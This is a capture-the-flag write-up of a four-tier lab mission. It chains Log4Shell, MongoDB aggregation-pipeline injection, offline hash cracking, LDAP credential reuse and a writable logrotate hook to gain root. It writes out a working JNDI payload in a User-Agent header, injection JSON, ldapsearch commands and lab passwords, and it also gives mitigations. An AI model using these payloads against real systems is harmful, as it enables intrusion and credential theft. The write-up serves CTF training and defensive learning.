# Hunting the Signal — Log4Shell, a Mongo aggregation oracle, and a world-writable logrotate hook

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | Hunting the Signal |
| **Category** | Network Exploitation (NX) — multi-tier pivot chain |
| **Difficulty** | Multi-tier mission · 890 pts |
| **Target** | `10.0.137.164:2222` — SSH (op-entry attack box) |
| **Flags** | 4 flags — `FLAG{TG-CAMP-4B8E1F0A-7C2D-EXPORT-SIGN}`<br>`FLAG{84abfe52ae716913251015f8ac501557}`<br>`FLAG{e3128d02bcb4aa91524deb27891725cd}`<br>`FLAG{9924f4c09b67c625b747aab35aaae884}` |

**Print edition:** [`pdf/hunting-the-signal.pdf`](../pdf/hunting-the-signal.pdf)


## TL;DR

Nordvik Solutions' estate is four tiers behind a single attack box. The document portal is a Spring Boot app whose only real logic is a servlet filter that logs every request URI and `User-Agent` through Log4j2 — Log4Shell gives root on `portal-01`. The document-store microservice passes a user-supplied Mongo aggregation `pipeline` straight to `aggregate()`, so a `$lookup` oracle enumerates collections and leaks `sha1(username:password)` hashes. The CI/CD account cracks to `football1`, its Drone API source embeds the LDAP bind account, and that account exposes `vault_admin`'s `telephoneNumber` — the vault SSH password. On the vault, a root-owned logrotate config runs a world-writable postrotate hook that copies the campaign identifier out of root's home.

## The brief

> The Relay is shrinking and the hunt has turned: the taskforce is no longer following clues, it is closing on the source. The campaign identifier, the thread you first pulled from Veloris that proved every attack is one operation, has resurfaced at Nordvik Solutions GmbH, a supply-chain data-integration firm inside The Broadcaster's Relay that signs the export manifests moving the campaign's hardware. Nordvik runs its platform on a small self-hosted Linux estate split across four network tiers: an application-tier document portal out front, a data tier hosting a document-store microservice and a CI/CD server, an identity tier running the corporate LDAP directory, and a secure tier housing the vault.
>
> Your handler, ANCHOR, has put you on an in-estate attack box, op-entry, because Nordvik's deeper hosts only call back to addresses inside the estate; there is no reaching them from outside. From op-entry the only service that answers is the internal document portal, and every deeper tier sits firewalled behind a trust boundary you must earn your way across.

**Flag format:** `FLAG{...}` · **Skills:** Database Exploitation, Network Exploitation

## What we were looking at

| Item | Detail |
|---|---|
| Target | `op-entry` attack box — `ssh operator@10.0.137.164 -p 2222` |
| Service | Spring Boot document portal at `portal-01:8080` (the only service op-entry can reach) |
| Supplied artefacts | `python3`, `curl`, `nc` on op-entry with internet egress |
| Credentials | `operator / 0pEntry-Tundra-2026!`; `svc_cicd / football1`; `vault_admin` pw `Vault-Ssh-2024-Nordvik` |

Nordvik signs the export manifests moving the campaign's hardware. We were inside the estate on an attack box whose only reachable service is the document portal; every deeper tier had to be earned in order.

## Mission map

| Tier | Host | Trust boundary | What it gave us |
|---|---|---|---|
| Attack box | `op-entry` `10.10.0.5` | only `portal-01:8080` reachable | launch host for the whole chain |
| Application | `portal-01` `10.10.1.10:8080` | Log4j logging filter | Log4Shell → root → flag 1 + `/etc/hosts` map |
| Data | `mongo-01` `10.10.2.10:3000`; `build-01` `10.10.2.20` | reached from portal | NoSQL pipeline injection → `svc_cicd` hash → flag 2 |
| Identity | `dir-01` `10.10.3.10:389` | reached from build-01 | LDAP `vault_admin.telephoneNumber` = SSH password |
| Secure | `vault-01` `10.10.4.10:22` | reached from build-01 | logrotate postrotate hook → campaign identifier |


### Chain at a glance

```text
 [0] op-entry 10.10.0.5 (attack box)   →  only portal-01:8080 reachable
      ▼
 [1] App  portal-01 10.10.1.10:8080   Spring Boot logs URI + User-Agent via Log4j2
      │  ${jndi:ldap://…} → length-preserving proxy → ExecTemplateJDK8 → reverse shell (root)
      ├─▶ Cold Front_1  FLAG{84abfe52ae716913251015f8ac501557}
      │  /etc/hosts → mongo-01, build-01
      ▼
 [2] Data  mongo-01 10.10.2.10:3000   aggregation pipeline injection ($lookup oracle)
      │  service_accounts: sha1(username:password) → rockyou → svc_cicd / football1
      ├─▶ Cold Front_2  FLAG{e3128d02bcb4aa91524deb27891725cd}   (build-01)
      │  /opt/drone/drone_api.py → LDAP bind cn=svc_deploy
      ▼
 [3] Identity  dir-01 10.10.3.10:389   uid=vault_admin telephoneNumber = vault SSH password
      ▼
 [4] Secure  vault-01 10.10.4.10:22   sudo logrotate → world-writable postrotate hook
      ├─▶ Cold Front_3  FLAG{9924f4c09b67c625b747aab35aaae884}
      └─▶ Cold Front_4  FLAG{TG-CAMP-4B8E1F0A-7C2D-EXPORT-SIGN}
```

## Flag ledger

| Flag | Slot | Host / path |
|---|---|---|
| `FLAG{84abfe52ae716913251015f8ac501557}` | Cold Front_1 | portal-01 — `/root/portal_flag.txt` (Log4Shell) |
| `FLAG{e3128d02bcb4aa91524deb27891725cd}` | Cold Front_2 | build-01 — `~/user_flag.txt` (svc_cicd) |
| `FLAG{9924f4c09b67c625b747aab35aaae884}` | Cold Front_3 | vault-01 — `~/user_flag.txt` (vault_admin) |
| `FLAG{TG-CAMP-4B8E1F0A-7C2D-EXPORT-SIGN}` | Cold Front_4 (crown) | vault-01 — `/root/vault_credentials.json` via logrotate hook |

> The brief carried reference values (`FLAG{7c91e4d8…}`, `FLAG{a4d82f91…}`, `FLAG{9e2c71d4…}`, `FLAG{TG-CAMP-7D3A9F2B-5E1C-QXPORT-V4N7}`) from a different lab seed; the four values above were read directly from the hosts in this instance.

## Reconnaissance

1. Enter the estate and confirm the topology:

```bash
sshpass -p '0pEntry-Tundra-2026!' ssh -p 2222 operator@10.0.137.164
getent hosts portal-01          # 10.10.1.10
curl -s http://portal-01:8080/  # Spring Boot "Nordvik Internal Document Portal"
```

2. The portal only exposes a stub surface:

```text
GET  /                      static HTML
POST /api/portal/login      always 401 (stub)
GET  /api/v1/admin          base64 "expired-token-do-not-use" (decoy)
GET  /api/debug/heapdump    always 401 (stub)
```

**Read:** every front-door credential form is a stub, so the real vulnerability is the logging filter — the only attacker-influenced logic in the jar.

## The investigation

**The portal's front door is a decoy.** Extracting `PortalController.class` from `portal.jar` and disassembling it showed `login()` builds the 401 map unconditionally, `heapdump()` builds the 401 body unconditionally, and `admin()` returns the base64 string `ZXhwaXJlZC10b2tlbi1kby1ub3QtdXNl` ("expired-token-do-not-use"). The only attacker-influenced logic is `UserAgentLoggingFilter`. That killed the credential/JWT/actuator hypotheses and pointed at Log4j.

**The callback proved the flaw before any exploit worked.** Sending `${jndi:ldap://10.10.0.5:9004/x}` in the `User-Agent` made `portal-01` open an LDAP `BindRequest` to our listener. `/proc/1/cmdline` then showed `-Dcom.sun.jndi.ldap.object.trustURLCodebase=true`, so the remote-class route was viable. The class name had to match the reference's `javaFactory` (`ExecTemplateJDK8`), and its static initializer opened a reverse shell.

**The document store's `pipeline` is the injection point.** `POST /api/v1/search` advertises `{term: string, pipeline?: [stages]}`; supplying `pipeline` appends arbitrary Mongo aggregation stages after the app's own `$match`. `$lookup` with a sub-pipeline is a collection-existence oracle regardless of field names, so a wordlist enumerated the database.

**The obvious credential was the trap.** `administrators` held `admin:Dk9#mQ7Lv2^` with the note "ROTATED 2025-11 - credential disabled, DO NOT USE"; it failed everywhere. `service_accounts` held the real thing: `svc_cicd` and `svc_backup` as `sha1(username + ":" + password)`, and rockyou cracked `svc_cicd` to `football1` almost instantly.

**The vault privesc is a root-owned logrotate config with a writable hook.** `sudo -n -l` allows `/usr/sbin/logrotate`; logrotate 3.19 refuses non-root configs, so the intended path is the *existing* root-owned `/etc/logrotate.d/vault-app`, whose `postrotate` runs `/usr/local/sbin/vault-logrotate-hook.sh` (mode `666`).

**The data tier's real door was the aggregation pipeline.** `POST /api/v1/search` advertises `{term, pipeline?}`, and the app appends the caller's `pipeline` directly after its own `$match` before calling `aggregate()`. That is the entire NoSQL injection: not a filter bypass but a *stage append*. `$addFields` and `$lookup` both worked, which told us the pipeline was passed through verbatim rather than validated; `$collStats`/`$indexStats` were rejected as "only valid as the first stage" because the app always prepends one, and `$unionWith` produced nothing — those negatives mapped the exact shape of the query the app builds. With `$lookup` as a collection-existence oracle, a wordlist enumerated the database without knowing a single field name.

**The CI host leaked the identity store by design.** `/opt/drone/drone_api.py`, running as root on 8000, embeds the LDAP bind DN/password inside its own `DEPLOY_LOG` entries — the same log the API serves at `/api/repos/nordvik/deploy-pipeline/builds/7/logs/1`. The decoy Jenkins page on 8080 that says "use the Drone pipeline" is a signpost, not a vulnerability: the intended path is to read the running service's own source, which is world-readable and carries the next hop's credential in plain text.

**Why the proxy rewrote at equal byte length.** The JNDI tool's LDAP reference pointed at its own Jetty on `:8180`, but we needed the target to fetch our class from `:9005`. A byte-rewriting TCP proxy replaced `http://10.10.0.5:8180/` with `http://10.10.0.5:9005/` — the same 22-byte length — so the surrounding LDAP BER length fields stayed valid. A naive string replace would have changed the payload length and corrupted the BER response; matching the byte count is what let the referral survive rewriting untouched.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| Brute-force / JWT / actuator on the portal | all routes are hard-coded stubs | the login is not the entry point |
| `administrators` credential `admin:Dk9#mQ7Lv2^` | rejected everywhere ("ROTATED … DO NOT USE") | a planted decoy, not the real account |
| `$collStats` / `$indexStats` / `$unionWith` in the pipeline | "only valid as the first stage" / nothing useful | the app always prepends a stage; `$lookup` is the oracle |
| SUID `/usr/local/bin/find` on the vault | owned by `vault_admin`, not root | a decoy; grants nothing |

### Where we got stuck

The two "credentials" the challenge wants you to see first — the portal login form and the `administrators` row — were the slowest hops because both are decoys. We burned time on the login stub and on a real-looking rotated password before accepting that the real account was `svc_cicd` in `service_accounts`, stored as a *salted-by-username* SHA1. The tell that unblocked it: the hash format (`sha1(username:password)`) means the username is the salt, so rockyou cracks it instantly.

## The breakthrough

`$lookup` with an *empty* sub-pipeline is a clean collection-enumeration oracle that needs no field knowledge: it errors differently for an existing versus a missing collection, so a wordlist can enumerate the database without knowing any field names. That single primitive turned a read-only search API into a full schema dump.

## Exploitation

### 1. portal-01 — Log4Shell in `UserAgentLoggingFilter`

```bash
nc -lvnp 9004
curl -s -A '${jndi:ldap://10.10.0.5:9004/probe}' http://portal-01:8080/
# -> 10.10.1.10 connects and sends an LDAP BindRequest
```

A JNDI reference server plus a byte-rewriting TCP proxy (replacing the `javaCodeBase` URL with an equal-length one) served our `ExecTemplateJDK8` class; its static initializer opened a reverse shell.

```bash
id          # uid=0(root)
cat /root/portal_flag.txt
# FLAG{84abfe52ae716913251015f8ac501557}
```

### 2. Data tier — NoSQL pipeline injection → `svc_cicd`

```bash
cat /etc/hosts
# 10.10.2.10 mongo-01   10.10.2.20 build-01   10.10.3.10 dir-01   10.10.4.10 vault-01
```

```json
{"term":"","pipeline":[
  {"$lookup":{"from":"products","pipeline":[{"$limit":1}],"as":"m0"}},
  {"$lookup":{"from":"administrators","pipeline":[{"$limit":1}],"as":"m1"}},
  {"$lookup":{"from":"service_accounts","pipeline":[{"$limit":1}],"as":"m2"}}
]}
```

```text
svc_cicd    52d50776481e45ec9f6708f7260cb8bc4c9b36c1   "CI/CD deploy account; SSH on build-01"
svc_backup  1428ec93c3490ff4b7928e61292e788aed9e850a   "nightly backup runner"
```

```python
# rockyou, 4 processes: sha1(b"svc_cicd:"+word) == 52d5...  ->  svc_cicd:football1
```

```bash
sshpass -p football1 ssh svc_cicd@10.10.2.20
cat ~/user_flag.txt
# FLAG{e3128d02bcb4aa91524deb27891725cd}
```

### 3. build-01 → identity tier credential

The Drone API source is world-readable and embeds the LDAP bind:

```python
LDAP_HOST = "10.10.3.10"
BIND_DN  = "cn=svc_deploy,ou=service,dc=nordvik,dc=internal"
BIND_PW  = "D3pl0yS3rv1c3!"
```

```bash
ldapsearch -x -H ldap://10.10.3.10:389 \
  -D 'cn=svc_deploy,ou=service,dc=nordvik,dc=internal' -w 'D3pl0yS3rv1c3!' \
  -b 'dc=nordvik,dc=internal' -s sub '(objectClass=*)'
```

```text
dn: uid=vault_admin,ou=users,dc=nordvik,dc=internal
telephoneNumber: Vault-Ssh-2024-Nordvik
```

### 4. vault-01 — root logrotate hook → campaign identifier

```bash
sshpass -p 'Vault-Ssh-2024-Nordvik' ssh vault_admin@10.10.4.10
cat ~/user_flag.txt
# FLAG{9924f4c09b67c625b747aab35aaae884}
sudo -n -l
# (ALL) NOPASSWD: /usr/sbin/logrotate
```

`/etc/logrotate.d/vault-app` runs a root postrotate hook (`su root root`) whose script is mode `666`:

```bash
sudo -n /usr/sbin/logrotate -f /etc/logrotate.d/vault-app
cat /tmp/vc.json
# {"campaign_identifier":"TG-CAMP-4B8E1F0A-7C2D-EXPORT-SIGN", ...}
```

## Capturing the flag

```text
$ cat /tmp/vc.json
{"campaign_identifier":"TG-CAMP-4B8E1F0A-7C2D-EXPORT-SIGN", ...}
```

Validation: the value is the `campaign_identifier` field from the root-owned `/root/vault_credentials.json`, copied by the world-writable hook we triggered through the allowed `sudo logrotate`; submitted wrapped as `FLAG{TG-CAMP-4B8E1F0A-7C2D-EXPORT-SIGN}`, matching the brief's campaign-identifier objective.

## How we solved it — reasoning

Every front-door credential form on the portal is a stub; the real vulnerability is the logging filter, and the JDK is launched with `trustURLCodebase=true`. In the data tier, the document store hands the raw Mongo aggregation pipeline to `aggregate()` — a `$lookup` with an empty sub-pipeline is a clean collection-enumeration oracle that needs no field knowledge. The two "credentials" the challenge wants you to see first (`login`, `administrators` "ROTATED") are decoys; the real account is in `service_accounts` as a *salted-by-username* SHA1. On the vault, the privesc is not the SUID `find` (owned by the unprivileged user) but the root-owned logrotate config whose postrotate hook is world-writable.

The exploitation had two subtleties worth recording. The JNDI reference's `javaCodeBase` had to be rewritten to our host *without changing its byte length* — a byte-rewriting TCP proxy swapped `http://10.10.0.5:8180/` for `http://10.10.0.5:9005/` (same 22-byte length) so the target fetched *our* class through an otherwise untouched LDAP BER response. And the class name had to match the reference's `javaFactory` (`ExecTemplateJDK8`), not the JDK 1.7 link — the exploit only fires when the loaded `ObjectFactory` name agrees with the referral. The discarded model — brute-forcing a login form that is a hard-coded 401 — was disproved the moment we disassembled `PortalController` and saw every handler build its response unconditionally.

## Traps and gotchas

- **The portal's "expired token" admin route is a decoy** — it returns a base64 string that decodes to "expired-token-do-not-use".
- **The `administrators` credential is deliberately marked "ROTATED … DO NOT USE"** and fails everywhere; don't chase it.
- **The Mongo pipeline always has a stage prepended**, so `$collStats`/`$indexStats` are rejected as "only valid as the first stage" — use `$lookup`.
- **The SUID `find` is owned by `vault_admin`, not root** — a decoy; the writable logrotate hook is the real privesc.
- **`$lookup` with an empty sub-pipeline is the enumeration oracle** — it errors differently for an existing versus a missing collection, so no field-name knowledge is needed.
- **The `administrators` row carries a fake-but-plausible password** (`Dk9#mQ7Lv2^`) specifically to burn time — the note "ROTATED … DO NOT USE" is the designers' honesty leaking through.
- **No banner pointed at Log4j** — the disassembly of `PortalController.class` is what proved every handler is a stub and the logging filter is the only real logic; the callback then confirmed the lookup.

## Defending against this

- **Upgrade Log4j and never launch a JVM with `trustURLCodebase=true`.** Log only sanitised, fixed fields rather than raw request headers — the `User-Agent` was attacker-controlled and reached the logger verbatim.
- **Never pass client-controlled data to `aggregate()`.** Allow-list pipeline stages and collection names; the injection was a raw stage append, and a `$lookup` enumeration oracle is exactly what an allow-list prevents.
- **Store password hashes with a per-user random salt and a memory-hard KDF**, not `sha1(username:password)` — the "salt" here is the username, which is known, so a rockyou sweep cracks it in seconds.
- **Do not embed service bind credentials in readable application source or deploy logs.** Use a secrets store; the Drone API's `BIND_PW` in its own log was the entire identity-tier hop.
- **Run logrotate hooks as a non-root account, and never make a hook script world-writable.** A root-owned config whose `postrotate` is mode `666` turns a `sudo logrotate` into an arbitrary root file copy.

## Appendix — chain summary

```text
Log4Shell (User-Agent filter) -> root@portal-01 -> flag 1
Mongo $lookup oracle -> service_accounts sha1 hashes -> svc_cicd:football1 -> build-01 -> flag 2
Drone API source -> LDAP bind -> vault_admin.telephoneNumber (SSH pw) -> vault-01 -> flag 3
sudo logrotate -> world-writable postrotate hook -> /root/vault_credentials.json -> campaign id
```

## Tags

`log4shell`, `jndi`, `trustURLCodebase`, `multi-tier-pivot`, `nosql-injection`, `mongodb-aggregation`, `express`, `ldap`, `rockyou`, `logrotate`, `privesc`, `decoys`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance (10.0.137.164), which expired at the end of the event; transcripts are the ones captured during the solve. The challenge has since been re-published on the ADFCSA 2026 Write-Ups board.*
